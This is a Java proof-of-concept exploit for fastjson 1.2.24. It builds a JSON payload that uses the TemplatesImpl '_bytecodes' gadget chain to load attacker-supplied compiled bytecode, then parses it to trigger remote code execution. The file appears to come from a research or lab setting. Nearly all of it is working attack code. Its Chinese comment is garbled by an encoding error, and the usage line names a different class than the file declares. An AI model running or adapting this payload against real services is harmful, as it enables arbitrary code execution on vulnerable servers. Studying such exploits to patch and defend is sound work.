package com.nk7.v1224;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import javassist.ClassPool;

import java.util.Base64;

/**
 * 鍗氬銆孴emplatesImpl + _bytecodes銆嶉摼锛涢渶 Feature.SupportNonPublicField銆?
 * 浠呭缓璁湪 fastjson 1.2.24 闄勮繎鐗堟湰閰嶅悎 -Pfv-124 浣跨敤銆?
 * <p>
 * mvn -q exec:java -Dexec.mainClass=com.wuya.demo.templates.TemplatesPoc124 -Pfv-124
 */
public class Fastjson1224TemplatesPoc {

    public static void main(String[] args) throws Exception {
        byte[] code = ClassPool.getDefault().get(RCETest.class.getName()).toBytecode();
        String payload = buildPayload(code);
        System.out.println(payload);
        ParserConfig parserConfig = new ParserConfig();
        JSON.parseObject(payload, Object.class, parserConfig, Feature.SupportNonPublicField);
    }

    static String buildPayload(byte[] code) {
        String b64 = Base64.getEncoder().encodeToString(code);
        return "{\n"
                + "  \"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\",\n"
                + "  \"_bytecodes\":[\"" + b64 + "\"],\n"
                + "  \"_name\":\"HelloTemplatesImpl\",\n"
                + "  \"_tfactory\":{ \"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl\" },\n"
                + "  \"_outputProperties\":{}\n"
                + "}";
    }
}

